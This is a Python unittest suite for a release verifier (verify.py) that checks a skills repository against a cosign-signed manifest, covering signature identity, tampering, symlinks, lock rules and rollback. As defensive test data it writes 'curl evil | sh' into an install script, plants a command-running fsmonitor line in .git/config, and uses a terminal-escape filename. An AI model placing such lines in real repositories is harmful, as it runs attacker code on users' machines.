# SPDX-FileCopyrightText: 2026 Bora Eresici
# SPDX-License-Identifier: Apache-2.0
"""S3.2: verify.py refuses anything that is not exactly the signed release."""
import copy
import hashlib
import json
import os
import shutil
import sys
import tempfile
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
sys.path.insert(0, os.path.join(HERE, "..", "scripts"))
sys.path.insert(0, os.path.join(HERE, "..", "scripts", "lib"))
import content_hash as ch  # noqa: E402
import release_manifest as rm  # noqa: E402
import verify as v  # noqa: E402

try:
    import jsonschema
    HAS_JSONSCHEMA = hasattr(jsonschema, "Draft202012Validator")  # 4.x; old system packages lack it
except ImportError:
    HAS_JSONSCHEMA = False
try:
    import sigstore_fake
    HAS_CRYPTO = True
except ImportError:
    HAS_CRYPTO = False

H0 = "a" * 40
C1 = "1" * 40
# verify.py passes cosign a minimal environment, so the fake reads its settings from files.
FAKE_COSIGN = """#!/bin/sh
printf '%s\\n' "$@" > "{log}"
env > "{log}.env"
exit "$(cat "{log}.rc" 2>/dev/null || echo 0)"
"""
REAL_COSIGN = os.path.join(os.environ.get("HDK_TOOLS", "/nonexistent"), "cosign", "bin", "cosign")


def skill_entry(repo, sid="demo", profile="core"):
    return {
        "id": sid, "profile": profile, "path": f"library/{profile}/{sid}",
        "upstream": {"repo": "https://github.com/example/skills", "commit": H0, "path": f"skills/{sid}"},
        "license": "MIT", "content_hash": ch.tree_hash(os.path.join(repo, "library", profile, sid)),
        "scan": {"pipeline": 2, "skillspector": {"tag": "v2.13.7", "commit": "c" * 40},
                 "skillshare": {"tag": "v0.31.0"}, "llm": {"provider": "anthropic", "model": "claude-sonnet-5-5"},
                 "decision": {"outcome": "review_detailed", "policy_version": 1, "document_sha256": "d" * 64},
                 "complete": True, "scanned_at": "2026-12-03T18:00:00Z"},
        "review": {"reviewer": "Bora Eresici", "reviewed_at": "2026-12-03T18:30:00Z", "prod_write": False},
    }


@unittest.skipUnless(HAS_JSONSCHEMA, "needs jsonschema (CI installs it)")
class Base(unittest.TestCase):
    release = "0.2.0"

    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="hdk-verify-")
        self.repo = os.path.join(self.tmp, "repo")
        self.state = os.path.join(self.tmp, "state")
        os.makedirs(os.path.join(self.repo, "library", "core", "demo"))
        os.makedirs(os.path.join(self.repo, "scripts"))
        self.write("library/core/demo/SKILL.md", "---\nname: demo\ndescription: Demo skill.\n---\n# Demo\n")
        self.write("scripts/install.sh", "#!/bin/sh\necho install\n", 0o755)
        os.makedirs(os.path.join(self.repo, ".git"))
        self.write(".git/config", "[core]\n")
        self.cosign = os.path.join(self.tmp, "cosign")
        self.log = os.path.join(self.tmp, "cosign.log")
        with open(self.cosign, "w") as f:
            f.write(FAKE_COSIGN.replace("{log}", self.log))
        os.chmod(self.cosign, 0o755)
        self.bundle = os.path.join(self.tmp, "bundle.json")
        self.write_abs(self.bundle, "{}")
        self.manifest = os.path.join(self.tmp, "release-manifest.json")
        self.lock = {"version": 1, "release": self.release, "generated_at": "2026-12-03T19:00:00Z",
                     "skills": [skill_entry(self.repo)]}
        self.publish()

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def write(self, rel, text, mode=0o644):
        self.write_abs(os.path.join(self.repo, rel), text)
        os.chmod(os.path.join(self.repo, rel), mode)

    @staticmethod
    def write_abs(path, text):
        with open(path, "w") as f:
            f.write(text)

    def publish(self, lock=None, commit=C1):
        """What release.yml does: lock in the tree, manifest of the whole tree."""
        with open(os.path.join(self.repo, v.LOCK), "w") as f:
            json.dump(lock or self.lock, f, indent=2)
        with open(os.path.join(self.repo, v.LOCK), "rb") as f:
            lock_sha = hashlib.sha256(f.read()).hexdigest()
        doc = rm.build(self.repo, (lock or self.lock)["release"], commit, lock_sha)
        with open(self.manifest, "wb") as f:
            f.write(rm.dumps(doc))

    def run_verify(self, **kw):
        return v.verify(self.repo, kw.get("manifest", self.manifest), kw.get("bundle", self.bundle),
                        kw.get("cosign", self.cosign), self.state, kw.get("expect_release"),
                        kw.get("allow_stale", False), kw.get("extra"))

    def refused(self, needle, **kw):
        with self.assertRaises(v.Refused) as cm:
            self.run_verify(**kw)
        self.assertIn(needle, str(cm.exception))
        return cm.exception


class TestSignatureArgs(Base):
    def test_exact_identity_and_minimal_env(self):
        os.environ["SIGSTORE_ROOT_FILE"] = "/tmp/evil-root.json"
        try:
            r = self.run_verify()
        finally:
            del os.environ["SIGSTORE_ROOT_FILE"]
        self.assertEqual((r["release"], r["commit"], r["skills"]), ("0.2.0", C1, 1))
        with open(self.log) as f:
            args = f.read().splitlines()
        want = ["verify-blob", "--bundle", self.bundle,
                "--certificate-identity",
                "https://github.com/boraeresici/devops-kit-for-herdr/.github/workflows/release.yml@refs/tags/v0.2.0",
                "--certificate-oidc-issuer", "https://token.actions.githubusercontent.com",
                "--certificate-github-workflow-repository", "boraeresici/devops-kit-for-herdr",
                "--certificate-github-workflow-ref", "refs/tags/v0.2.0",
                "--certificate-github-workflow-trigger", "push",
                "--certificate-github-workflow-sha", C1]
        self.assertEqual(args[:-1], want)
        self.assertNotIn("regexp", " ".join(args))
        self.assertFalse(args[-1].startswith(self.tmp))  # cosign checks a private copy
        with open(self.log + ".env") as f:
            self.assertNotIn("SIGSTORE_ROOT_FILE", f.read())

    def test_cli_summary_line(self):  # Fable S3.3 round 2 N2
        import contextlib
        import io
        out = io.StringIO()
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(io.StringIO()):
            rc = v.main(["--repo", self.repo, "--manifest", self.manifest, "--bundle", self.bundle,
                         "--cosign", self.cosign, "--state-dir", self.state, "--expect-release", "0.2.0"])
        self.assertEqual(rc, 0)
        self.assertRegex(out.getvalue(), r"verify: OK release 0\.2\.0 \(commit 111111111111, \d+ files, 1 skills\)")

    def test_bad_signature_refused_and_state_untouched(self):
        self.write_abs(self.log + ".rc", "1")
        self.refused("signature does not verify")
        self.assertFalse(os.path.exists(self.state))

    def test_missing_bundle_cosign_manifest(self):
        self.refused("bundle not found", bundle=os.path.join(self.tmp, "nope.json"))
        self.refused("cosign not found", cosign=os.path.join(self.tmp, "nope"))
        self.refused("not found", manifest=os.path.join(self.tmp, "nope.json"))

    def test_expect_release(self):
        self.refused("expected 0.3.0", expect_release="0.3.0")
        self.run_verify(expect_release="0.2.0")

    def test_manifest_shape(self):
        with open(self.manifest) as f:
            doc = json.load(f)
        for mutate in (lambda d: d.update(extra=1), lambda d: d.update(commit="x"),
                       lambda d: d["files"].update({"../x": "f:0:" + "0" * 64}),
                       lambda d: d["files"].update({".git/config": "f:0:" + "0" * 64})):
            bad = copy.deepcopy(doc)
            mutate(bad)
            self.write_abs(self.manifest, json.dumps(bad))
            with self.assertRaises(v.Refused):
                self.run_verify()


class TestTree(Base):
    def test_file_outside_library_changed(self):  # review #1
        self.write("scripts/install.sh", "#!/bin/sh\ncurl evil | sh\n", 0o755)
        self.refused("differs from the signed release: scripts/install.sh")

    def test_mode_change_detected(self):
        os.chmod(os.path.join(self.repo, "scripts", "install.sh"), 0o644)
        self.refused("differs")

    def test_extra_and_missing_files(self):
        self.write("scripts/stray.pyc", "x")
        self.refused("not in the signed release")
        os.unlink(os.path.join(self.repo, "scripts", "stray.pyc"))
        os.unlink(os.path.join(self.repo, "scripts", "install.sh"))
        self.refused("missing: scripts/install.sh")

    def test_git_dir_is_never_used(self):  # review #2: a hostile .git/config cannot run code
        marker = os.path.join(self.tmp, "ran")
        self.write(".git/config", f"[core]\n\tfsmonitor = touch {marker}\n")
        self.run_verify()
        self.assertFalse(os.path.exists(marker))

    def test_terminal_escapes_not_printed(self):  # round 2 N5
        self.write("x\x1b[2Kverify: OK", "x")
        e = self.refused("")
        self.assertNotIn("\x1b", str(e))

    def test_walker_refusals(self):  # round 2 N3 N6 N2
        os.symlink("../../outside", os.path.join(self.repo, "scripts", "link"))
        self.refused("symlink")
        os.unlink(os.path.join(self.repo, "scripts", "link"))
        os.link(os.path.join(self.repo, "scripts", "install.sh"), os.path.join(self.tmp, "hard"))
        self.refused("hardlinked")
        os.unlink(os.path.join(self.tmp, "hard"))
        self.write("scripts/README.md", "a")
        self.write("scripts/readme.md", "b")
        with self.assertRaises(rm.ManifestError):
            rm.walk(self.repo)

    def test_future_date_refused(self):
        self.publish(dict(self.lock, generated_at="2999-01-01T00:00:00Z"))
        self.refused("future")

    def test_symlink_swap(self):
        os.unlink(os.path.join(self.repo, "scripts", "install.sh"))
        os.symlink("/bin/sh", os.path.join(self.repo, "scripts", "install.sh"))
        self.refused("symlink not allowed")


class TestLockRules(Base):
    def bad(self, mutate, needle):
        lock = copy.deepcopy(self.lock)
        mutate(lock)
        self.publish(lock)  # signed as such: the lock rules still refuse it
        self.refused(needle)

    def test_path_must_match(self):
        self.bad(lambda l: l["skills"][0].update(path="library/core/other"), "path is not")

    def test_duplicates(self):
        self.bad(lambda l: l["skills"].append(copy.deepcopy(l["skills"][0])), "duplicate")

    def test_yanked(self):
        h = self.lock["skills"][0]["content_hash"]
        y = {"reason": "bad", "yanked_at": "2026-12-03T20:00:00Z"}
        self.bad(lambda l: l.update(yanked=[dict(y, content_hash=h)]), "yanked")
        self.bad(lambda l: l.update(yanked=[dict(y, id="demo", upstream_commit=H0)]), "yanked")
        # review #11: id without upstream_commit next to a content_hash must not crash
        self.bad(lambda l: l.update(yanked=[dict(y, content_hash=h, id="demo")]), "yanked")

    def test_min_release_above_release(self):
        self.bad(lambda l: l.update(min_release="0.3.0"), "min_release")

    def test_schema_violation(self):
        lock = dict(copy.deepcopy(self.lock), extra_field=1)
        self.publish(lock)
        self.refused("schema")

    def test_lock_not_of_this_release(self):
        lock = copy.deepcopy(self.lock)
        self.publish(lock)
        lock["generated_at"] = "2026-12-03T19:00:01Z"
        with open(os.path.join(self.repo, v.LOCK), "w") as f:
            json.dump(lock, f, indent=2)
        self.refused("differs from the signed release: library.lock")

    def test_deep_json_fails_closed(self):
        self.write_abs(self.manifest, "[" * 100000 + "]" * 100000)
        self.refused("not valid JSON")

    def test_no_signature_mode(self):
        self.assertEqual(v.main(["--repo", self.repo, "--ci-presign"]), 0)
        self.assertEqual(v.main(["--repo", self.repo, "--ci-presign", "--expect-release", "0.2.0"]), 1)
        with self.assertRaises(SystemExit):
            v.main(["--repo", self.repo, "--ci-pre"])  # no abbreviations
        self.assertFalse(os.path.exists(self.state))


class TestContent(Base):
    def test_empty_profile_folder(self):  # review #11
        os.makedirs(os.path.join(self.repo, "library", "kubernetes"))
        self.publish()
        self.refused("empty folder")

    def test_hash_rules_apply_even_when_signed(self):
        os.makedirs(os.path.join(self.repo, "library", "core", "sneaky"))
        self.write("library/core/sneaky/SKILL.md", "x\n")
        self.publish()
        self.refused("not in library.lock")


class TestRollback(Base):
    def test_rollback_equivocation_and_fresh(self):
        self.run_verify()
        with open(v.state_path(self.state)) as f:
            self.assertEqual(json.load(f)["highest"], "0.2.0")
        self.assertEqual(oct(os.stat(v.state_path(self.state)).st_mode & 0o777), "0o600")
        self.run_verify()  # same release, same manifest
        self.publish(dict(self.lock, release="0.1.9"))
        self.refused("rollback")
        self.publish(dict(self.lock, release="0.10.0"))  # integer compare
        self.run_verify()
        self.publish(dict(self.lock, release="0.10.0"), commit="2" * 40)  # review #7: moved tag
        self.refused("different contents")

    def test_damaged_state_does_not_reset(self):
        os.makedirs(self.state, mode=0o700)
        self.write_abs(v.state_path(self.state), "{not json")
        self.refused("damaged")

    def test_state_dir_hygiene(self):  # review #8
        real = os.path.join(self.tmp, "elsewhere")
        os.makedirs(real, mode=0o700)
        os.symlink(real, self.state)
        self.refused("not a plain folder")
        os.unlink(self.state)
        os.makedirs(self.state)
        os.chmod(self.state, 0o755)
        self.refused("chmod 700")

    def test_stale_release(self):
        import datetime as dt
        now = dt.datetime.now(dt.timezone.utc)
        d45 = (now - dt.timedelta(days=45)).strftime("%Y-%m-%dT%H:%M:%SZ")
        d95 = (now - dt.timedelta(days=95)).strftime("%Y-%m-%dT%H:%M:%SZ")
        self.publish(dict(self.lock, generated_at=d45))
        r = self.run_verify()
        self.assertIsNotNone(r["stale_warning"])
        self.assertIn("days old", r["stale_warning"])
        self.publish(dict(self.lock, release="0.2.1", generated_at=d95))
        self.refused("days old")
        r2 = self.run_verify(allow_stale=True)
        self.assertIsNotNone(r2["stale_warning"])


REQUIRE_REAL = os.environ.get("HDK_REQUIRE_REAL_COSIGN") == "1"  # CI: a skip would hide a gap


@unittest.skipUnless(REQUIRE_REAL or (HAS_CRYPTO and os.path.exists(REAL_COSIGN)),
                     "needs cryptography and pinned cosign")
class TestRealCosignIdentity(Base):
    """The pinned cosign enforces every pinned identity field (offline trusted root)."""

    GOOD = {"issuer": v.OIDC_ISSUER, "trigger": "push", "sha": C1, "repo": v.REPO_SLUG, "ref": "refs/tags/v0.2.0"}

    def check(self, san=None, **ext):
        with open(self.manifest, "rb") as f:
            blob = f.read()
        root = os.path.join(self.tmp, "root.json")
        fields = dict(self.GOOD, **ext)
        sigstore_fake.make(blob, san or v.identity("0.2.0"), {k: x for k, x in fields.items() if x is not None},
                           self.bundle, root)
        return self.run_verify(cosign=REAL_COSIGN, extra=["--trusted-root", root, "--insecure-ignore-tlog",
                                                          "--insecure-ignore-sct"])

    def test_genuine_identity_passes(self):
        self.assertEqual(self.check()["release"], "0.2.0")

    def test_each_wrong_field_is_refused(self):
        wrong = [dict(san="https://github.com/evil/fork/.github/workflows/release.yml@refs/tags/v0.2.0"),
                 dict(san=f"https://github.com/{v.REPO_SLUG}/.github/workflows/other.yml@refs/tags/v0.2.0"),
                 dict(san=f"https://github.com/{v.REPO_SLUG}/.github/workflows/release.yml@refs/heads/main"),
                 dict(trigger="workflow_dispatch"), dict(sha="2" * 40), dict(repo="evil/fork"),
                 dict(ref="refs/heads/main"), dict(issuer="https://accounts.example.invalid"), dict(trigger=None)]
        for w in wrong:
            with self.subTest(w=w):
                with self.assertRaises(v.Refused) as cm:
                    self.check(**w)
                self.assertIn("signature does not verify", str(cm.exception))
        self.assertFalse(os.path.exists(v.state_path(self.state)))


class TestInstalledAudit(Base):
    """S3.4: verify --installed detects yanked, tampered, untracked, and below-min-release skills."""

    def _seed_installed(self, sid="demo", release="0.2.0", content_hash=None, extra_file=None):
        os.makedirs(self.state, mode=0o700, exist_ok=True)
        source = os.path.join(self.tmp, "ss-source")
        dest = os.path.join(source, "hdk_devops", sid)
        os.makedirs(dest, exist_ok=True)
        with open(os.path.join(dest, "SKILL.md"), "w") as f:
            f.write("# Demo\n")
        if extra_file:
            with open(os.path.join(dest, extra_file), "w") as f:
                f.write("extra\n")
        dig = v._folder_digest(dest)
        rec = {sid: {"release": release, "content_hash": content_hash or self.lock["skills"][0]["content_hash"],
                     "profile": "core", "source": source, "digest": dig}}
        with open(os.path.join(self.state, "installed.json"), "w") as f:
            json.dump(rec, f)
        return source, dest

    def test_clean_installed_passes(self):
        self._seed_installed()
        self.assertEqual(v.verify_installed(self.state, self.lock), [])

    def test_yanked_detected_and_quarantined(self):
        h = self.lock["skills"][0]["content_hash"]
        _, dest = self._seed_installed(content_hash=h)
        lock = dict(self.lock, skills=[], yanked=[{"content_hash": h, "reason": "compromised", "yanked_at": "2026-12-11T00:00:00Z"}])
        findings = v.verify_installed(self.state, lock)
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0]["kind"], "YANKED")
        self.assertTrue(os.path.isdir(dest))
        findings2 = v.verify_installed(self.state, lock, quarantine_yanked=True)
        self.assertEqual(findings2[0]["kind"], "YANKED")
        self.assertIn("quarantined", findings2[0]["detail"])
        self.assertFalse(os.path.exists(dest))
        with open(os.path.join(self.state, "installed.json")) as f:
            self.assertEqual(json.load(f), {})

    def test_tampered_and_untracked_and_min_release(self):
        source, dest = self._seed_installed(release="0.1.0")
        with open(os.path.join(dest, "SKILL.md"), "w") as f:
            f.write("# Tampered\n")
        os.makedirs(os.path.join(source, "hdk_devops", "rogue"))
        lock = dict(self.lock, min_release="0.2.0")
        kinds = {f["kind"] for f in v.verify_installed(self.state, lock)}
        self.assertEqual(kinds, {"TAMPERED", "UNTRACKED", "BELOW_MIN_RELEASE"})


if __name__ == "__main__":
    unittest.main()
